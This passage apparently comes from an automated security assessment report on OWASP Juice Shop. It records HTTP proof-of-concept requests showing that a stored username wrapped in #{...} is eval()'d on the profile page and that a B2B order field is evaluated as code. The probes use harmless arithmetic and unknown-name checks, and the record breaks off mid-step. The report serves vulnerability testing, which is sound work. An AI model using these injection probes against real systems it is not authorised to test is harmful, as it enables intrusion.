**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second addition pair #{2860+6912}
```

```http
POST /profile HTTP/1.1

username=vrff84943bc#{2860+6912}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 48** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile shows 9772 confirming consistent evaluation
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrff84943bc9772</p>
```

**Normal request · step 49** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrff84943bc_baseline_user⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 50** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5140 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrff84943bc#{2860*6911}
input, decoded: username=vrff84943bc#{2860*6911}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrff84943bc%23%7B2860%2A6911%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5140 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrff84943bc⟦19765460⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrff84943bc#{2860+6911}
input, decoded: username=vrff84943bc#{2860+6911}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrff84943bc%23%7B2860%2B6911%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5128 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5140 → 5128 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrff84943bc⟦9771⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrff84943bc#{2860*6912}
input, decoded: username=vrff84943bc#{2860*6912}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrff84943bc%23%7B2860%2A6912%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5140 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrff84943bc⟦19768320⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrff84943bc#{2860+6912}
input, decoded: username=vrff84943bc#{2860+6912}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrff84943bc%23%7B2860%2B6912%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5128 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5140 → 5128 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrff84943bc⟦9772⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5140 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5128 B

the agent said: "Username set to vrff84943bc#{expr} is eval()'d server-side on GET /profile, so arithmetic inside #{...} is computed and reflected in the rendered page username field."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-exchanges.json`, `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png` · [test details](#details-t-008)

<a id="t-050"></a>
#### 🟥 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-21 18:20 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) |

**What the test showed:** Code injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 43, 53: 302; baseline input, read with /profile, steps 44, 54: 200; true condition, steps 45, 49, 55, 59: 302, the same answer; true condition, read with /profile, steps 46, 50, 56, 60: its result returned; false condition, steps 47, 51, 57, 61: 302, the same answer; false condition, read with /profile, steps 48, 52, 58, 62: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5134 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5132 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5134 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5132 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5137 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 200, 5135 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| 22 | `GET /profile` | account-1 | 500, 1044 bytes |
| 23 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png)

![Evidence image evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png](evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 53, 54, 55, 56, 57, 58, 59, 60, 61, 62.

```text
Test agent's account: An authenticated user stored a username of the form #{expression} and the server evaluated it with eval() on every profile view, returning the computed arithmetic result instead of the literal text, proving server-side code execution via the stored username field.
```

**Normal request · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline username set
```

```http
POST /profile HTTP/1.1

{"username":"vrfa3429a82-baseline"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 44** · `GET /profile` as account-1 → 200, 5130 bytes

```text
Test agent: Baseline profile view shows literal-derived username display
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{4456*6892}
```

```http
POST /profile HTTP/1.1

{"username":"#{ 4456*6892 /*vrfa3429a82*/ }"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5127 bytes

```text
Test agent: Profile page shows evaluated product 30710752
Verifier's observation: its result returned
⟦30710752⟧: computed product of attacker-sent expression, not literal input
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦30710752⟧</p>
```

**Attack · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{4456+6892}
```

```http
POST /profile HTTP/1.1

{"username":"#{ 4456+6892 /*vrfa3429a82*/ }"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Profile page shows evaluated sum 11348
Verifier's observation: its result returned
⟦11348⟧: computed sum differs from product, confirming real evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11348⟧</p>
```

**Control · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second pair: #{4456*6893}
```

```http
POST /profile HTTP/1.1

{"username":"#{ 4456*6893 /*vrfa3429a82*/ }"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 50** · `GET /profile` as account-1 → 200, 5127 bytes

```text
Test agent: Profile shows 30715208, confirming consistent evaluation
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">30715208</p>
```

**Control · step 51** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second pair: #{4456+6893}
```

```http
POST /profile HTTP/1.1

{"username":"#{ 4456+6893 /*vrfa3429a82*/ }"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8
```

**Outcome · step 52** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Profile shows 11349
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<p style="margin-top: 8px; color: #FFFFFF; text-align: center;">11349</p>
```

**Normal request · step 53** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfa3429a82-baseline⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 54** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5130 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧ ⟦4456*6892⟧ /*vrfa3429a82*/ }"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5127 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5130 → 5127 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦30710752⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧ ⟦4456+6892⟧ /*vrfa3429a82*/ }"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5124 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5130 → 5124 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11348⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 59** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧ ⟦4456*6893⟧ /*vrfa3429a82*/ }"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5127 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5130 → 5127 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦30715208⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 61** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧ ⟦4456+6893⟧ /*vrfa3429a82*/ }"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5124 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5130 → 5124 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11349⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5127 B · 200, 5124 B

the agent said: "Stored username matching #{...} is passed to eval() on GET /profile; setting username to #{arithmetic expression} should cause the server to evaluate it and reflect the computed result in the profile page instead of the literal text."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-exchanges.json`, `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png` · [test details](#details-t-050)

<a id="t-049"></a>
#### 🟥 T-049 · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 18:22 UTC | [F-049](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 36, 40: evaluated without error; known name 'Number', steps 38, 42: evaluated without error; unknown name, steps 35, 37, 39, 41: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 19 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Sending orderLinesData values referencing an unknown identifier reliably triggers a 500 error inside notevil's evaluator, while values referencing known JS globals succeed with 200, showing the input is evaluated as code server-side. The response never exposes the computed result, and no sandbox escape beyond this was demonstrated.
```

**Attack · step 35** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: orderLinesData references an unknown name
Verifier's observation: evaluation failed
⟦"orderLinesData":"1+(vrf06b6eb3e8b)"⟧: attacker-controlled input evaluated as code
⟦/juice-shop/node_modules/notevil/index.js:380⟧: error originates inside the notevil evaluator, proving server-side evaluation
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd",⟦"orderLinesData":"1+(vrf06b6eb3e8b)"⟧}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>⟦/juice-shop/node_modules/notevil/index.js:380⟧</title>
```

**Control · step 36** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: orderLinesData references a known name (undefined)
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrff9e4b9bd","orderNo":"2146707400e9c4aad58f8105a2603743","paymentDue":"2027-01-04T18:21:35.925Z"}
```

**Attack · step 37** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: second unknown name attempt
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrff9e4b9bd","orderLinesData":"1+(vrfe57d28671a)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 38** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
